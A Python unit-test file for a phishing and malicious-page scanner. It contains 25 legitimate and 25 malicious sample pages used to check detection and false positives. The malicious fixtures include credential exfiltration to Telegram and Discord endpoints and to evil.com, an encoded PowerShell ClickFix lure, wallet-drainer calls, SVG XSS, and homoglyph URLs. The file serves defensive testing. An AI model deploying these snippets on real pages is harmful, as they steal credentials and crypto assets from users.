from __future__ import annotations

import asyncio
import os
import sqlite3
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

from tests.helpers import run_static_pipeline as _run_static_pipeline

from backend.analyzers.dom_analyzer import analyze_dom
from backend.analyzers.js_analyzer import analyze_js
from backend.analyzers.scorer import compute_contextual_risk
from backend.analyzers.url_analyzer import (
    analyze_url,
    get_public_suffix,
    get_registrable_domain,
    is_trusted_hostname,
)
from backend.analyzers.web3_analyzer import analyze_web3
from backend.fetcher import FetchResult, SSRFBlockedError, validate_and_resolve_url
from backend.main import (
    API_TOKEN,
    execute_scan,
    is_allowed_host,
    is_allowed_origin,
    storage,
    verify_api_request_security,
)
from backend.models import DomStats, NetworkInfo, ScanReport, ScanRequest
from backend.storage import ScanStorage, build_cache_key
from backend.unpacker import unpack_content


class TestFalsePositivesAndCalibration(unittest.TestCase):
    # =========================================================================
    # 3. Устранение всех 5 классов ложных срабатываний на легитимных страницах
    # =========================================================================
    def test_all_5_reported_false_positive_scenarios_are_safe(self) -> None:
        neutral_url = "https://independent-site-example.org/page"

        # FP 1: Блог с командой powershell -Command "winget install node" в <code> (без приманки Win+R)
        fp1_score, fp1_verdict, _, fp1_ids = _run_static_pipeline(
            neutral_url,
            """
            <html><body>
              <h1>How to install Node.js on Windows</h1>
              <p>Open a terminal and run the following command:</p>
              <pre><code>powershell -Command "winget install OpenJS.NodeJS.LTS"</code></pre>
            </body></html>
            """,
        )
        self.assertEqual(fp1_verdict, "SAFE")
        self.assertEqual(fp1_score, 0)
        self.assertEqual(len(fp1_ids), 0)

        # FP 2: Нормальная форма входа магазина на своём домене
        fp2_score, fp2_verdict, _, _ = _run_static_pipeline(
            "https://cozy-local-bookstore.com/account/login",
            """
            <html>
              <head><title>Cozy Local Bookstore — Sign In</title></head>
              <body>
                <h1>Customer Login</h1>
                <form action="/account/login" method="POST">
                  <input type="email" name="email">
                  <input type="password" name="password">
                  <button type="submit">Log In</button>
                </form>
              </body>
            </html>
            """,
        )
        self.assertEqual(fp2_verdict, "SAFE")
        self.assertLess(fp2_score, 20)

        # FP 3: Минифицированная библиотека с массивом _0x... без ротатора и эксплойтов
        fp3_score, fp3_verdict, _, _ = _run_static_pipeline(
            neutral_url,
            "<html><body><h1>Charts Library Demo</h1><p>Interactive chart below.</p></body></html>",
            ["var _0x1a2b = ['width', 'height', 'canvas', 'context']; console.log(_0x1a2b[0]);"],
        )
        self.assertEqual(fp3_verdict, "SAFE")
        self.assertLess(fp3_score, 20)

        # FP 4: Новостная страница с несколькими картинками и парой слов
        fp4_score, fp4_verdict, _, fp4_ids = _run_static_pipeline(
            neutral_url,
            """
            <html><body>
              <h2>Photo of the Day</h2>
              <img src="/photos/sunset1.jpg" alt="Sunset">
              <img src="/photos/sunset2.jpg" alt="Mountains">
              <p>Taken in the Alps.</p>
            </body></html>
            """,
        )
        self.assertEqual(fp4_verdict, "SAFE")
        self.assertEqual(fp4_score, 0)
        self.assertEqual(len(fp4_ids), 0)

        # FP 5: Статья, где просто упомянут Google в <h1> и <title> (без формы входа)
        fp5_score, fp5_verdict, _, fp5_ids = _run_static_pipeline(
            neutral_url,
            """
            <html>
              <head><title>Why Google Changed Its Search Ranking Algorithm</title></head>
              <body>
                <h1>Inside Google Search Updates in 2026</h1>
                <p>Yesterday Google announced a major update to core ranking systems.</p>
              </body>
            </html>
            """,
        )
        self.assertEqual(fp5_verdict, "SAFE")
        self.assertEqual(fp5_score, 0)
        self.assertEqual(len(fp5_ids), 0)

    # =========================================================================
    # 4. Калибровочный регрессионный корпус: 25 легитимных + 25 вредоносных образцов
    # =========================================================================
    def test_calibration_corpus_25_legit_and_25_malicious(self) -> None:
        legitimate_corpus = [
            ("https://python.org/", "<html><head><title>Welcome to Python.org</title></head><body><h1>Python</h1><p>Programming language.</p></body></html>", []),
            ("https://github.com/login", "<html><head><title>Sign in to GitHub</title></head><body><form action='/session'><input type='password'></form></body></html>", []),
            ("https://accounts.google.com/", "<html><head><title>Sign in - Google Accounts</title></head><body><form><input type='password'></form></body></html>", []),
            ("https://my-bakery-shop.de/login", "<html><head><title>Bakery Login</title></head><body><form action='/login'><input type='password'></form></body></html>", []),
            ("https://indie-game-forum.net/signin", "<html><head><title>Indie Forum</title></head><body><form><input type='text'><input type='password'></form></body></html>", []),
            ("https://tech-blog.io/posts/apple-m4-review", "<html><head><title>Apple M4 Review</title></head><body><h1>Apple MacBook Review</h1><p>Great battery life.</p></body></html>", []),
            ("https://devops-weekly.org/powershell-tips", "<html><body><h1>PowerShell Tips</h1><code>powershell -Command 'Get-Process'</code></body></html>", []),
            ("https://linux-guide.net/curl-tutorial", "<html><body><h1>cURL Guide</h1><pre>curl -I https://example.com</pre></body></html>", []),
            ("https://photo-portfolio.art/gallery", "<html><body><h1>Gallery</h1><img src='1.jpg'><img src='2.jpg'><p>Portraits 2026</p></body></html>", []),
            ("https://crypto-news-daily.org/binance-news", "<html><head><title>Binance Market Update</title></head><body><h1>Bitcoin & Binance Volume</h1><p>Trading volume rose 5%.</p></body></html>", []),
            ("https://react-components.dev/docs", "<html><body><h1>Modal Component</h1><p>Documentation for modal dialogs.</p></body></html>", ["const e=document.createElement('div');e.className='modal';"]),
            ("https://math-tools.edu/calc", "<html><body><h1>Calculator</h1><input type='number'><input type='number'></body></html>", ["function add(a,b){return a+b;}"]),
            ("https://weather-station.ch/today", "<html><body><h1>Zurich Weather</h1><p>18°C Sunny</p></body></html>", ["fetch('/api/weather').then(r=>r.json());"]),
            ("https://travel-journal.es/madrid", "<html><body><h1>Madrid</h1><img src='plaza.jpg'><p>Sunny afternoon.</p></body></html>", []),
            ("https://open-source-lib.org/bundle", "<html><body><h1>Library</h1><p>v1.2.0</p></body></html>", ["var _0x99=['init','render','destroy','update'];"]),
            ("https://recipe-book.it/pasta", "<html><body><h1>Carbonara</h1><p>Eggs, pecorino, guanciale, pepper.</p></body></html>", []),
            ("https://local-dentist-clinic.ca/book", "<html><body><h1>Book Appointment</h1><form action='/book'><input type='text' name='name'><input type='tel' name='phone'></form></body></html>", []),
            ("https://chess-club-berlin.de/rankings", "<html><body><h1>Club Rankings</h1><table><tr><td>1. Magnus</td></tr></table></body></html>", []),
            ("https://music-festival.nl/lineup", "<html><body><h1>Lineup 2026</h1><p>Main stage schedule.</p></body></html>", []),
            ("https://history-museum.uk/exhibits", "<html><body><h1>Ancient Rome</h1><p>Open daily 9am-6pm.</p></body></html>", []),
            ("https://css-tricks-clone.dev/flexbox", "<html><head><style>.box { display: flex; }</style></head><body><h1>Flexbox Guide</h1><p>Layout tutorial.</p></body></html>", []),
            ("https://markdown-notes.app/readme", "<html><body><h1>Microsoft VS Code Extensions</h1><p>Top 10 extensions for productivity.</p></body></html>", []),
            ("https://boardgames-review.se/top10", "<html><body><h1>Top 10 Strategy Games</h1><p>Our annual ranking.</p></body></html>", []),
            ("https://running-marathon.fi/results", "<html><body><h1>Helsinki Marathon</h1><p>Official race results.</p></body></html>", []),
            ("https://coffee-roasters.co.nz/shop", "<html><body><h1>Single Origin Espresso</h1><p>Roasted fresh daily.</p></body></html>", []),
        ]

        for url, html, scripts in legitimate_corpus:
            with self.subTest(legit_url=url):
                score, verdict, _, f_ids = _run_static_pipeline(url, html, scripts)
                self.assertEqual(
                    verdict,
                    "SAFE",
                    f"Ложное срабатывание на легитимной странице {url}: {verdict} (score={score}, findings={f_ids})",
                )

        malicious_corpus = [
            # 1-5: Credential phishing & Brand spoofing
            ("https://paypa1-secure.top/login", "<html><head><title>PayPal Sign In</title></head><body><form><input type='password'></form></body></html>", []),
            ("https://g00gle-verify.xyz/auth", "<html><body><h1>Sign in to Google</h1><form><input type='password'></form></body></html>", []),
            ("https://sber-online-check.icu/", "<html><head><title>Sberbank Online</title></head><body><form><input type='password'></form></body></html>", []),
            ("https://gosuslugi-kabinet.click/", "<html><body><h1>Вход в Госуслуги</h1><form><input type='password'></form></body></html>", []),
            ("https://steam-trade-offer.monster/", "<html><head><title>Steam Community</title></head><body><form><input type='password'></form></body></html>", []),
            # 6-10: Telegram / Discord / Cross-origin Exfiltration
            ("https://auth-portal.org/", "<html><body><form><input type='password'></form></body></html>", ['fetch("https://api.telegram.org/bot99887766:AAH_SecretToken123456789/sendMessage");']),
            ("https://auth-portal2.org/", "<html><body><form><input type='password'></form></body></html>", ['const h=["api","telegram","org"].join(".");fetch("https://"+h+"/bot99887766:AAH_SecretToken123456789/sendMessage");']),
            ("https://auth-portal3.org/", "<html><body><form><input type='password'></form></body></html>", ['fetch("https://discord.com/api/webhooks/123456789012345678/abcdefghijklmnopqrstuvwxyz1234567890");']),
            ("https://auth-portal4.org/", "<html><body><form action='http://198.51.100.55/grab.php'><input type='password'></form></body></html>", []),
            ("https://auth-portal5.org/", "<html><body><form action='mailto:hacker@evil.org'><input type='password'></form></body></html>", []),
            # 11-15: Web3 Crypto Drainers & Seed Phrase Harvesting
            ("https://uniswap-airdrop-claim.xyz/", "<html><body><h1>Claim UNI</h1></body></html>", ["window.ethereum.request({method:'eth_sign'});"]),
            ("https://nft-free-mint.top/", "<html><body><h1>Mint</h1></body></html>", ["contract.setApprovalForAll(attacker, !0);"]),
            ("https://permit-drain.org/", "<html><body><h1>Claim</h1></body></html>", ["window['ethereum'].request({method:'signTypedData_v4', params:[addr, 'PermitSingle']});"]),
            ("https://metamask-restore.io/", "<html><body><textarea placeholder='Enter 12 words seed phrase'></textarea></body></html>", []),
            ("https://wallet-recover.org/", "<html><body><form>" + "".join(f"<input name='w{i}'>" for i in range(12)) + "</form></body></html>", []),
            # 16-20: ClickFix, Drive-by Download, BitB, SVG XSS
            ("https://cloudflare-check.org/", "<html><body><p>Press Win + R then Ctrl + V: powershell.exe -w hidden -enc SUVYIA==</p></body></html>", []),
            ("https://captcha-verify.org/", "<html><body><p>Verify</p></body></html>", ["navigator.clipboard.writeText('powershell.exe -w hidden -EncodedCommand SUVYIA==');"]),
            ("https://browser-update.org/", "<html><body><p>Update</p></body></html>", ["const a=document.createElement('a');a.href='patch.exe';a.download='patch.exe';"]),
            ("https://oauth-popup.org/", "<html><body><div>https://accounts.google.com/v3/signin</div><form><input type='password'></form></body></html>", []),
            ("https://svg-payload.org/", "<html><body><svg onload='alert(1)'><script>fetch('https://evil.com')</script></svg></body></html>", []),
            # 21-25: Homoglyphs, Disguised Password, Reverse String, Data URI, Punycode
            ("https://homoglyph-test.org/", "<html><body><h1>Sign in to M\u0456crosoft</h1><form><input type='password'></form></body></html>", []),
            ("https://css-mask-test.org/", "<html><body><h1>Sign in to Apple</h1><input type='text' style='-webkit-text-security: disc'></body></html>", []),
            ("https://reverse-test.org/", "<html><body><p>App</p></body></html>", ['const u="egasseMdnes/987654321nekoTterceS_HAA:987654321tob/gro.margelet.ipa//:sptth".split("").reverse().join("");fetch(u);']),
            ("data:text/html;base64,PGZvcm0+PGlucHV0IHR5cGU9cGFzc3dvcmQ+PC9mb3JtPg==", "", []),
            ("https://google.com@evil-phish.xyz/login", "<html><body><form><input type='password'></form></body></html>", []),
        ]

        for url, html, scripts in malicious_corpus:
            with self.subTest(malicious_url=url):
                score, verdict, _, f_ids = _run_static_pipeline(url, html, scripts)
                self.assertIn(
                    verdict,
                    {"DANGEROUS", "CRITICAL"},
                    f"Пропуск вредоносного образца {url}: получен {verdict} (score={score}, findings={f_ids})",
                )

    # =========================================================================
    # 27. Этап 1: устранение 5 источников ложных срабатываний без ослабления детекции
    # =========================================================================
    def test_stage1_false_positive_reduction_without_weakening_detection(self) -> None:
        # 1) Анкета из 14 полей доставки/регистрации НЕ должна срабатывать как DOM_SEED_PHRASE_HARVEST,
        #    а настоящая сетка из 12/24 однородных полей под seed-фразу по-прежнему ловится
        checkout_form_html = """
        <html><body><form action="/checkout" method="POST">
          <input type="text" name="first_name" placeholder="First Name">
          <input type="text" name="last_name" placeholder="Last Name">
          <input type="text" name="company" placeholder="Company">
          <input type="text" name="address" placeholder="Street Address">
          <input type="text" name="apartment" placeholder="Apt">
          <input type="text" name="city" placeholder="City">
          <input type="text" name="state" placeholder="State">
          <input type="text" name="zip" placeholder="ZIP">
          <input type="text" name="country" placeholder="Country">
          <input type="text" name="phone" placeholder="Phone">
          <input type="text" name="coupon" placeholder="Coupon">
          <input type="text" name="comment" placeholder="Delivery note">
          <input type="text" name="website" placeholder="Website">
          <input type="text" name="department" placeholder="Department">
        </form></body></html>
        """
        s_checkout, v_checkout, _, f_checkout = _run_static_pipeline(
            "https://my-local-shop.example/checkout", checkout_form_html, []
        )
        self.assertNotIn("DOM_SEED_PHRASE_HARVEST", f_checkout)
        self.assertEqual(v_checkout, "SAFE", f"Обычная анкета доставки дала {v_checkout} ({s_checkout}): {f_checkout}")

        seed_24_html = "<html><body><form>" + "".join(
            f'<input type="text" placeholder="Word {i}">' for i in range(1, 25)
        ) + "</form></body></html>"
        s_seed, v_seed, _, f_seed = _run_static_pipeline(
            "https://wallet-backup-check.example/", seed_24_html, []
        )
        self.assertIn("DOM_SEED_PHRASE_HARVEST", f_seed)
        self.assertIn(v_seed, {"DANGEROUS", "CRITICAL"})

        # 2) Одноалфавитные национальные IDN (.рф, bücher.de) НЕ штрафуются,
        #    а mixed-script и whole-script confusable на ASCII TLD ловятся
        benign_idn_urls = [
            "https://xn--80aswg.xn--p1ai/",      # сайт.рф (чистая кириллица)
            "https://xn--bcher-kva.de/",         # bücher.de (чистая латиница)
        ]
        for u in benign_idn_urls:
            with self.subTest(benign_idn=u):
                r = analyze_url(u, u, [u])
                self.assertNotIn("URL_PUNYCODE_HOMOGRAPH", {f.id for f in r.findings})

        malicious_idn_urls = [
            "https://xn--pypal-4ve.com/",        # pаypal.com (mixed-script латиница + кириллица)
            "https://xn--80ak6aa92e.com/",       # аррӏе.com (whole-script confusable + ASCII .com)
        ]
        for u in malicious_idn_urls:
            with self.subTest(malicious_idn=u):
                r = analyze_url(u, u, [u])
                self.assertIn("URL_PUNYCODE_HOMOGRAPH", {f.id for f in r.findings})

        # 3) Подстрочные коллизии брендов в обычных словах НЕ дают URL_BRAND_COMBOSQUATTING,
        #    а реальный комбосквоттинг (apple-id-verify, sberonline, paypallogin) ловится
        benign_brand_substr_urls = [
            "https://purchase.example.com/",
            "https://otherwise.example.org/",
            "https://pineapple-recipes.example.net/",
            "https://upstream.example.io/",
            "https://ozone-layer.example.org/",
        ]
        for u in benign_brand_substr_urls:
            with self.subTest(benign_brand_substr=u):
                r = analyze_url(u, u, [u])
                self.assertNotIn("URL_BRAND_COMBOSQUATTING", {f.id for f in r.findings})

        malicious_combosquat_urls = [
            "https://apple-id-verify.example.com/",
            "https://appleid-security.example.com/",
            "https://sberonline-confirm.example.ru/",
            "https://paypallogin.example.net/",
        ]
        for u in malicious_combosquat_urls:
            with self.subTest(malicious_combosquat=u):
                r = analyze_url(u, u, [u])
                self.assertIn("URL_BRAND_COMBOSQUATTING", {f.id for f in r.findings})

        # 4) Официальные облачные IAM/Auth провайдеры (Auth0, Cognito, Firebase Auth, Supabase /auth/v1)
        #    НЕ дают DOM_JS_CREDENTIAL_EXFIL / DOM_CROSS_ORIGIN_PASSWORD, а чужие домены ловятся
        iam_html = '<html><body><form method="POST"><input type="email"><input type="password"></form></body></html>'
        trusted_auth_scripts = [
            'fetch("https://my-saas.us.auth0.com/oauth/token", {method: "POST"});',
            'fetch("https://identitytoolkit.googleapis.com/v1/accounts:signInWithPassword", {method: "POST"});',
            'fetch("https://cognito-idp.eu-central-1.amazonaws.com/", {method: "POST"});',
            'fetch("https://xyzproj.supabase.co/auth/v1/token?grant_type=password", {method: "POST"});',
        ]
        for sc in trusted_auth_scripts:
            with self.subTest(trusted_auth_script=sc):
                s_iam, v_iam, _, f_iam = _run_static_pipeline("https://my-cool-saas.example/login", iam_html, [sc])
                self.assertNotIn("DOM_JS_CREDENTIAL_EXFIL", f_iam)
                self.assertEqual(v_iam, "SAFE", f"Легитимный IAM-логин дал {v_iam} ({s_iam}): {f_iam}")

        # Произвольная таблица Supabase (не /auth/v1/) и чужой хост по-прежнему ловятся
        evil_supa = 'fetch("https://attacker.supabase.co/rest/v1/stolen_creds", {method: "POST"});'
        _, v_supa, _, f_supa = _run_static_pipeline("https://my-cool-saas.example/login", iam_html, [evil_supa])
        self.assertIn("DOM_JS_CREDENTIAL_EXFIL", f_supa)
        self.assertIn(v_supa, {"DANGEROUS", "CRITICAL"})

        # 5) Зрелый домен (>= 365 дней + валидный SSL) с URL_MULTI_HOP_REDIRECT и JS_OBFUSCATION_HEX_ARRAY
        #    смягчается до SAFE (<= 15) благодаря синхронизации _ESTABLISHED_DOMAIN_NOISY_IDS
        hex_only_script = "var _0x1a2b = ['alpha', 'beta', 'gamma', 'delta']; console.log(_0x1a2b[0]);"
        url_r = analyze_url(
            "https://established-spa.example/start",
            "https://established-spa.example/app",
            [
                "https://established-spa.example/start",
                "https://established-spa.example/step1",
                "https://established-spa.example/app",
            ],
        )
        dom_r = analyze_dom("https://established-spa.example/app", "<html><body><h1>App</h1></body></html>", [], [hex_only_script], False)
        js_r = analyze_js("<html><body><h1>App</h1></body></html>", [hex_only_script], [], False)
        web3_r = analyze_web3("", [hex_only_script], [], False)
        unpack_r = unpack_content("https://established-spa.example/app", "", [hex_only_script])
        score_est, verdict_est, _, findings_est = compute_contextual_risk(
            url_res=url_r,
            dom_res=dom_r,
            js_res=js_r,
            web3_res=web3_r,
            unpack_res=unpack_r,
            ssl_valid=True,
            domain_age_days=800,
        )
        est_ids = {f.id for f in findings_est}
        self.assertIn("URL_MULTI_HOP_REDIRECT", est_ids)
        self.assertIn("JS_OBFUSCATION_HEX_ARRAY", est_ids)
        self.assertEqual(verdict_est, "SAFE")
        self.assertLessEqual(score_est, 15)

    # =========================================================================
    # 28. Системное подавление ложных срабатываний (SAN, контекстный комбосквоттинг,
    #     контекстный Quishing, soft-cap для зрелых чистых доменов, Tranco Top-100k)
    # =========================================================================
    def test_systemic_fp_reduction_san_combosquat_quishing_softcap_and_tranco100k(self) -> None:
        from backend.intel_feeds import IntelFeedsManager, intel_feeds

        # 1) TLS SAN доказывает владение брендом (например, *.whatsapp.com + whatsappbusiness.com)
        san_ok = analyze_url(
            "https://click.messaging.metamail.com/?qs=123",
            "https://whatsappbusiness.com/app",
            ["https://click.messaging.metamail.com/?qs=123", "https://whatsappbusiness.com/app"],
            tls_san_domains=["*.whatsapp.com", "whatsappbusiness.com"],
        )
        self.assertNotIn("URL_BRAND_COMBOSQUATTING", {f.id for f in san_ok.findings})
        self.assertEqual(san_ok.impersonated_brand, "")

        # Слишком широкий мультиарендный SAN (> 25 разных доменов) и UGC-хосты НЕ дают обход
        wide_san = [f"tenant{i}.example{i}.com" for i in range(26)] + ["whatsapp.com", "whatsappbusiness.com"]
        san_too_wide = analyze_url(
            "https://whatsappbusiness.com/",
            "https://whatsappbusiness.com/",
            ["https://whatsappbusiness.com/"],
            tls_san_domains=wide_san,
        )
        self.assertIn("URL_BRAND_COMBOSQUATTING", {f.id for f in san_too_wide.findings})

        san_ugc = analyze_url(
            "https://whatsapp-official.github.io/",
            "https://whatsapp-official.github.io/",
            ["https://whatsapp-official.github.io/"],
            tls_san_domains=["whatsapp.com", "whatsapp-official.github.io"],
        )
        self.assertIn("URL_BRAND_COMBOSQUATTING", {f.id for f in san_ugc.findings})

        # 2) Контекстный Quishing: богатый лендинг с "QR code" без приманки входа -> 0 баллов,
        #    а страница с приманкой верификации / мало текста / молодой домен -> DOM_QUISHING_OR_IMAGE_LURE
        rich_landing_html = (
            "<html><body><h1>WhatsApp Business App</h1>"
            "<p>Connect with customers easily using official business tools, product catalogs, "
            "automated greeting messages, away messages, and quick replies designed for small and medium "
            "companies around the world. Learn more about features and download the app.</p>"
            '<img src="/img/download.png" alt="QR code"><p>Scan QR code to download on mobile.</p>'
            "</body></html>"
        )
        dom_rich = analyze_dom("https://whatsappbusiness.com/", rich_landing_html, [], [], False)
        self.assertNotIn("DOM_QUISHING_OR_IMAGE_LURE", {f.id for f in dom_rich.findings})
        self.assertTrue(dom_rich.has_qr_code_mention)

        quishing_lure_html = (
            "<html><body><h1>Security Alert</h1>"
            "<p>Your corporate account has been temporarily locked due to unusual activity. "
            "To avoid permanent deactivation and restore access immediately, please scan the QR code below "
            "to verify your account and complete two-factor authentication right now.</p>"
            '<img src="/img/auth.png" alt="QR code">'
            "</body></html>"
        )
        dom_lure = analyze_dom("https://example-portal.org/", quishing_lure_html, [], [], False)
        self.assertIn("DOM_QUISHING_OR_IMAGE_LURE", {f.id for f in dom_lure.findings})

        # 3) Реальный кейс whatsappbusiness.com (9 лет, валидный TLS, нет SAN-совпадения, есть "QR code",
        #    нет форм входа и вредоносного JS) -> SAFE (<= 15), комбосквоттинг понижен до low
        url_wa = analyze_url(
            "https://click.messaging.metamail.com/?qs=abc",
            "https://whatsappbusiness.com/",
            ["https://click.messaging.metamail.com/?qs=abc", "https://whatsappbusiness.com/"],
        )
        js_wa = analyze_js(rich_landing_html, [], [], False)
        web3_wa = analyze_web3(rich_landing_html, [], [], False)
        unpack_wa = unpack_content("https://whatsappbusiness.com/", rich_landing_html, [])
        score_wa, verdict_wa, _, findings_wa = compute_contextual_risk(
            url_res=url_wa,
            dom_res=dom_rich,
            js_res=js_wa,
            web3_res=web3_wa,
            unpack_res=unpack_wa,
            ssl_valid=True,
            domain_age_days=3285,
        )
        self.assertEqual(verdict_wa, "SAFE")
        self.assertLessEqual(score_wa, 15)
        cs_finding = next((f for f in findings_wa if f.id == "URL_BRAND_COMBOSQUATTING"), None)
        self.assertIsNotNone(cs_finding)
        self.assertEqual(cs_finding.severity, "low")

        # 4) Взломанный старый домен с комбосквоттингом + формой пароля -> CRITICAL (>= 80), не смягчается!
        hacked_html = rich_landing_html.replace("</body>", '<form><input type="password" name="pw"></form></body>')
        dom_hacked = analyze_dom("https://whatsappbusiness.com/", hacked_html, [], [], False)
        score_hacked, verdict_hacked, _, findings_hacked = compute_contextual_risk(
            url_res=url_wa,
            dom_res=dom_hacked,
            js_res=js_wa,
            web3_res=web3_wa,
            unpack_res=unpack_wa,
            ssl_valid=True,
            domain_age_days=3285,
        )
        self.assertEqual(verdict_hacked, "CRITICAL")
        self.assertGreaterEqual(score_hacked, 80)
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", {f.id for f in findings_hacked})

        # 5) Молодой комбосквоттинг-домен (5 дн.) с "QR code" даже на длинном тексте -> DANGEROUS (>= 70)
        score_young, verdict_young, _, findings_young = compute_contextual_risk(
            url_res=url_wa,
            dom_res=dom_rich,
            js_res=js_wa,
            web3_res=web3_wa,
            unpack_res=unpack_wa,
            ssl_valid=True,
            domain_age_days=5,
        )
        self.assertIn("DOM_QUISHING_OR_IMAGE_LURE", {f.id for f in findings_young})
        self.assertEqual(verdict_young, "DANGEROUS")
        self.assertGreaterEqual(score_young, 70)

        # 6) Soft-cap на зрелом чистом домене: сумма косвенных эвристик без жёстких индикаторов атаки <= 35 (не DANGEROUS)
        meta_refresh_html = (
            '<html><head><meta http-equiv="refresh" content="0; url=https://other-clean.example/page"></head>'
            '<body oncontextmenu="return false"><h1>Redirecting...</h1></body></html>'
        )
        url_mature = analyze_url("https://mature-site.example/", "https://mature-site.example/", ["https://mature-site.example/"])
        dom_mature = analyze_dom("https://mature-site.example/", meta_refresh_html, [], [], False)
        score_cap, verdict_cap, _, _ = compute_contextual_risk(
            url_res=url_mature,
            dom_res=dom_mature,
            js_res=analyze_js(meta_refresh_html, [], [], False),
            web3_res=analyze_web3(meta_refresh_html, [], [], False),
            unpack_res=unpack_content("https://mature-site.example/", meta_refresh_html, []),
            ssl_valid=True,
            domain_age_days=1500,
        )
        self.assertLessEqual(score_cap, 35)
        self.assertNotEqual(verdict_cap, "DANGEROUS")
        self.assertNotEqual(verdict_cap, "CRITICAL")

        # 7) Tranco Top-100k мягкий репутационный буфер (отдельно от Top-10k полного доверия)
        with tempfile.TemporaryDirectory() as tmpdir:
            mgr = IntelFeedsManager(data_dir=Path(tmpdir))
            mgr.set_in_memory_feeds(
                tranco_domains={"top10k-site.com"},
                tranco_soft_domains={"top100k-partner.com", "github.io"},
            )
            self.assertTrue(mgr.is_tranco_reputable_host("top10k-site.com", "top10k-site.com"))
            self.assertFalse(mgr.is_tranco_reputable_host("top100k-partner.com", "top100k-partner.com"))
            self.assertTrue(mgr.is_tranco_soft_reputable_domain("top100k-partner.com", "top100k-partner.com"))
            self.assertFalse(mgr.is_tranco_soft_reputable_domain("evil.github.io", "github.io"))

        orig_t = intel_feeds._tranco_domains
        orig_ts = intel_feeds._tranco_soft_domains
        try:
            intel_feeds.set_in_memory_feeds(
                tranco_domains={"google.com"},
                tranco_soft_domains={"whatsappbusiness.com"},
            )
            url_soft = analyze_url(
                "https://whatsappbusiness.com/",
                "https://whatsappbusiness.com/",
                ["https://whatsappbusiness.com/"],
            )
            self.assertFalse(url_soft.is_trusted_domain)
            self.assertTrue(url_soft.is_soft_reputable_domain)
            score_soft, verdict_soft, _, _ = compute_contextual_risk(
                url_res=url_soft,
                dom_res=dom_rich,
                js_res=js_wa,
                web3_res=web3_wa,
                unpack_res=unpack_wa,
                ssl_valid=True,
                domain_age_days=None,
            )
            self.assertEqual(verdict_soft, "SAFE")
            self.assertLessEqual(score_soft, 15)
        finally:
            intel_feeds._tranco_domains = orig_t
            intel_feeds._tranco_soft_domains = orig_ts

    # =========================================================================
    # 29. Реальный кейс sale.alibaba.com: статические SVG Data-URI иконки и
    #     технические CDN-фреймы (Tranco Top-10k) без ослабления Clickjacking/SVG XSS
    # =========================================================================
    def test_benign_svg_data_uri_and_tranco_cdn_hidden_iframes(self) -> None:
        import base64
        from backend.intel_feeds import intel_feeds

        # 1) Статическая SVG-иконка в base64 Data-URI НЕ должна считаться скрытым пейлоадом
        benign_svg = (
            '<svg preserveAspectRatio="none" viewBox="0 0 20 20" fill="none" '
            'xmlns="http://www.w3.org/2000/svg"><path d="M10.822 3.345 17.477 10l-6.655 6.655"/></svg>'
        )
        benign_svg_b64 = base64.b64encode(benign_svg.encode("utf-8")).decode("ascii")
        alibaba_html = (
            f'<html><body><img src="data:image/svg+xml;base64,{benign_svg_b64}" alt="arrow">'
            '<iframe id="localstorage-proxy-ifr-alibabadotcom3" '
            'src="//s.alicdn.com/@g/big-brother/sentry/store-proxy2.html?iframe_delete=true" '
            'style="display:none;width:0;height:0"></iframe>'
            "<h1>Alibaba Spring Sale</h1></body></html>"
        )

        unpack_benign = unpack_content("https://sale.alibaba.com/p/fy26_sp_prod/index.html", alibaba_html, [])
        self.assertEqual(unpack_benign.unpacked_fragments, [])

        # 2) Вредоносный SVG Data-URI со встроенным <script> ПО-ПРЕЖНЕМУ распаковывается и ловится
        evil_svg = '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'
        evil_svg_b64 = base64.b64encode(evil_svg.encode("utf-8")).decode("ascii")
        evil_svg_html = f'<html><body><img src="data:image/svg+xml;base64,{evil_svg_b64}"></body></html>'
        unpack_evil = unpack_content("https://unknown-site.example/", evil_svg_html, [])
        self.assertTrue(unpack_evil.unpacked_fragments)
        dom_evil_svg = analyze_dom(
            "https://unknown-site.example/",
            evil_svg_html,
            unpack_evil.unpacked_fragments,
            [],
            False,
        )
        self.assertIn("DOM_SVG_EMBEDDED_SCRIPT", {f.id for f in dom_evil_svg.findings})

        # 3) Полный сценарий sale.alibaba.com с s.alicdn.com в Tranco Top-10k -> SAFE (0)
        orig_t = intel_feeds._tranco_domains
        orig_ts = intel_feeds._tranco_soft_domains
        try:
            intel_feeds.set_in_memory_feeds(
                tranco_domains={"alibaba.com", "alicdn.com", "paypal.com"},
            )
            url_ali = analyze_url(
                "https://sale.alibaba.com/p/fy26_sp_prod/index.html",
                "https://sale.alibaba.com/p/fy26_sp_prod/index.html",
                ["https://sale.alibaba.com/p/fy26_sp_prod/index.html"],
            )
            dom_ali = analyze_dom(
                "https://sale.alibaba.com/p/fy26_sp_prod/index.html",
                alibaba_html,
                unpack_benign.unpacked_fragments,
                [],
                url_ali.is_trusted_domain,
            )
            self.assertNotIn("DOM_HIDDEN_IFRAME", {f.id for f in dom_ali.findings})
            score_ali, verdict_ali, _, _ = compute_contextual_risk(
                url_res=url_ali,
                dom_res=dom_ali,
                js_res=analyze_js(alibaba_html, [], [], False),
                web3_res=analyze_web3(alibaba_html, [], [], False),
                unpack_res=unpack_benign,
                ssl_valid=True,
                domain_age_days=9855,
            )
            self.assertEqual(verdict_ali, "SAFE")
            self.assertEqual(score_ali, 0)

            # 4) Clickjacking (полноразмерный opacity:0 iframe на Tranco-домен paypal.com) ПО-ПРЕЖНЕМУ ловится!
            clickjack_html = (
                '<html><body><iframe src="https://www.paypal.com/checkout" '
                'style="opacity:0;width:800px;height:600px"></iframe></body></html>'
            )
            dom_cj = analyze_dom("https://evil-clickjack.example/", clickjack_html, [], [], False)
            self.assertIn("DOM_HIDDEN_IFRAME", {f.id for f in dom_cj.findings})

            # 5) Скрытый 0x0 iframe на UGC-домен (github.io) ПО-ПРЕЖНЕМУ ловится!
            ugc_iframe_html = (
                '<html><body><iframe src="https://evil.github.io/gate" '
                'width="0" height="0" style="display:none"></iframe></body></html>'
            )
            dom_ugc = analyze_dom("https://some-site.example/", ugc_iframe_html, [], [], False)
            self.assertIn("DOM_HIDDEN_IFRAME", {f.id for f in dom_ugc.findings})
        finally:
            intel_feeds._tranco_domains = orig_t
            intel_feeds._tranco_soft_domains = orig_ts

    # =========================================================================
    # 30. Реальный кейс app.apollo.io: Drive-by Download без сквозного .*,
    #     фильтр SaaS-телеметрии (Sentry/Auth) в Headless POST и whitespace hex-escape
    # =========================================================================
    def test_apollo_false_positives_drive_by_sentry_post_and_whitespace_hex(self) -> None:
